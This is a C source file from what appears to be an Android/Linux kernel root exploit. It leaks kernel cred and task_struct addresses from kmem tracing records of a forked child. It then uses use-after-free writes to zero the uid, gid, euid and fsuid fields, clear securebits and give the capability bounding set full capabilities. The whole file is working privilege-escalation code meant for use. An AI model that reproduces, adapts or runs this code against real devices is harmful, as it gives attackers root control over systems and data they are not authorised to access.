/*
 * Credential discovery and the uid-0 patch.
 *
 * The same kmem ring layout wacom-native / timer-native use on 6.1:
 *
 *   kmem_cache_alloc: [pid-4] [site] [ptr] [req] [alloc]
 *
 * A fork+exec child leaves its committed cred (prepare_creds, req 0xb8,
 * alloc 0xc0) in the ring under the child's pid; the task_struct comes from
 * the parent's fork() (dup_task_struct, req/alloc 0x1500..0x1780) under the
 * parent's pid.  The child blocks before exec until the parent turns tracing
 * on, so both records are inside one clean window.
 */
#include "histogram.h"

int scan_cred(const unsigned char *b, size_t n, int pid,
              unsigned long long *site_out, unsigned long long *ptr_out)
{
    int found = 0;

    for (size_t i = 16; i + 24 <= n; i += 4) {
        unsigned long long ptr, site;

        if (u32le(b, i - 12) != (unsigned)pid)
            continue;
        ptr = u64le(b, i);
        if (!is_kernel_ptr(ptr) || u64le(b, i + 8) != CRED_REQ_SIZE ||
            u64le(b, i + 16) != CRED_ALLOC_SIZE)
            continue;
        site = u64le(b, i - 8);
        if (!is_kernel_ptr(site))
            continue;
        if (!found) {
            *site_out = site;
            *ptr_out = ptr;
        }
        found++;
    }
    return found;
}

static int task_alloc_size(unsigned long long v)
{
    return v >= TASK_ALLOC_BYTES && v <= TASK_ALLOC_MAX;
}

int scan_task(const unsigned char *b, size_t n, int pid,
              unsigned long long *out)
{
    int found = 0;

    for (size_t i = 8; i + 32 <= n; i += 4) {
        unsigned long long site, ptr, req, alloc;

        if (u32le(b, i - 4) != (unsigned)pid)
            continue;
        site = u64le(b, i);
        if ((site & 0x1fffffULL) != TASK_SITE_LOW21)
            continue;
        ptr = u64le(b, i + 8);
        req = u64le(b, i + 16);
        alloc = u64le(b, i + 24);
        if (!is_kernel_ptr(ptr))
            continue;
        if (!task_alloc_size(req) && !task_alloc_size(alloc))
            continue;
        *out = ptr;
        found++;
    }
    return found;
}

/* Fork a child that blocks on fd 3, then execs `wait` (private committed cred). */
static pid_t spawn_wait_child(int cpu, int *go_w, int *st_r)
{
    int go[2] = { -1, -1 }, st[2] = { -1, -1 };
    pid_t p;

    if (pipe(go) != 0 || pipe(st) != 0) {
        if (go[0] >= 0) { close(go[0]); close(go[1]); }
        if (st[0] >= 0) { close(st[0]); close(st[1]); }
        return -1;
    }
    p = fork();
    if (p == 0) {
        int g2, s2;
        char ch;

        close(go[1]);
        close(st[0]);
        g2 = fcntl(go[0], F_DUPFD, 20);
        s2 = fcntl(st[1], F_DUPFD, 20);
        if (g2 < 0 || s2 < 0)
            _exit(125);
        close(go[0]);
        close(st[1]);
        dup2(g2, 3);
        close(g2);
        dup2(s2, 4);
        close(s2);
        pin_cpu(cpu);
        if (read(3, &ch, 1) != 1)
            _exit(126);
        {
            char *const av[] = { (char *)"/proc/self/exe", (char *)"wait", NULL };
            char *const ep[] = { (char *)"PATH=/system/bin:/system/xbin", NULL };

            execve("/proc/self/exe", av, ep);
        }
        _exit(127);
    }
    close(go[0]);
    close(st[1]);
    if (p < 0) {
        close(go[1]);
        close(st[0]);
        return -1;
    }
    *go_w = go[1];
    *st_r = st[0];
    return p;
}

int discover_cred(int cpu, unsigned char *raw, size_t cap,
                  pid_t *out_pid, int *out_go, int *out_st,
                  unsigned long long *out_cred, unsigned long long *out_task)
{
    for (int attempt = 0; attempt < 4; attempt++) {
        int go_w = -1, st_r = -1;
        pid_t p;
        unsigned long long site = 0, cred = 0, task = 0;
        int hello = 0, hits = 0;
        size_t nbytes = 0;

        trace_start();
        p = spawn_wait_child(cpu, &go_w, &st_r);
        if (p < 0) {
            trace_stop();
            return -1;
        }
        if (write(go_w, "A", 1) != 1)
            wlog("[!] cred: go write failed errno=%d\n", errno);
        usleep(50000);
        trace_stop();

        for (int c = 0; c < 8; c++) {
            long n = trace_read_cpu(c, raw, cap);

            if (n <= 0)
                continue;
            nbytes += (size_t)n;
            if (!cred)
                hits = scan_cred(raw, (size_t)n, (int)p, &site, &cred);
            if (!task)
                (void)scan_task(raw, (size_t)n, (int)getpid(), &task);
        }
        wlog("[cred] attempt=%d child=%d raw=%zu hits=%d cred=%#llx task=%#llx\n",
             attempt, (int)p, nbytes, hits, cred, task);
        if (cred) {
            struct pollfd pf = { .fd = st_r, .events = POLLIN };

            if (poll(&pf, 1, 2000) > 0 &&
                read(st_r, &hello, sizeof(hello)) == sizeof(hello) &&
                hello == CHILD_HELLO) {
                wlog("[+] cred: child=%d cred=%#llx task=%#llx site_low=%#x\n",
                     (int)p, cred, task, (unsigned)(site & 0x1fffff));
                *out_pid = p;
                *out_go = go_w;
                *out_st = st_r;
                *out_cred = cred;
                *out_task = task;
                return 0;
            }
            wlog("[!] cred: heartbeat missing hello=%#x\n", hello);
        }
        close(go_w);
        close(st_r);
        kill(p, SIGKILL);
        waitpid(p, NULL, 0);
    }
    return -1;
}

/*
 * Patch the worker's committed cred with exact 8-byte UAF writes:
 *   +0x04 uid,gid        -> 0
 *   +0x0c suid,sgid      -> 0
 *   +0x14 euid,egid      -> 0
 *   +0x1c fsuid,fsgid    -> 0
 *   +0x24 securebits     -> 0 (preserve the upper 32 bits of the qword)
 *   +0x40 cap_bset       -> CAPFULL
 * The next execve() sees euid 0 with securebits 0 and rebuilds
 * permitted/effective from the full bounding set.
 */
int patch_cred(unsigned long long cred)
{
    unsigned long long cur = 0, want = 0;

    if (hist_write8(cred + CRED_UID, 0, "cred.uid", VERIFY_EXACT) != 0)
        return -1;
    if (hist_write8(cred + CRED_UID + 0x08, 0, "cred.suid", VERIFY_EXACT) != 0)
        return -1;
    if (hist_write8(cred + CRED_UID + 0x10, 0, "cred.euid", VERIFY_EXACT) != 0)
        return -1;
    if (hist_write8(cred + CRED_UID + 0x18, 0, "cred.fsuid", VERIFY_EXACT) != 0)
        return -1;

    if (kread64(cred + CRED_SECUREBITS, &cur) != 0) {
        wlog("[!] cred: cannot read securebits word\n");
        return -1;
    }
    want = cur & 0xffffffff00000000ULL; /* clear securebits, keep cap_inh */
    if (hist_write8(cred + CRED_SECUREBITS, want, "cred.securebits",
                    VERIFY_EXACT) != 0)
        return -1;
    if (hist_write8(cred + CRED_CAP_BSET, CAPFULL, "cred.cap_bset",
                    VERIFY_EXACT) != 0)
        return -1;
    return 0;
}
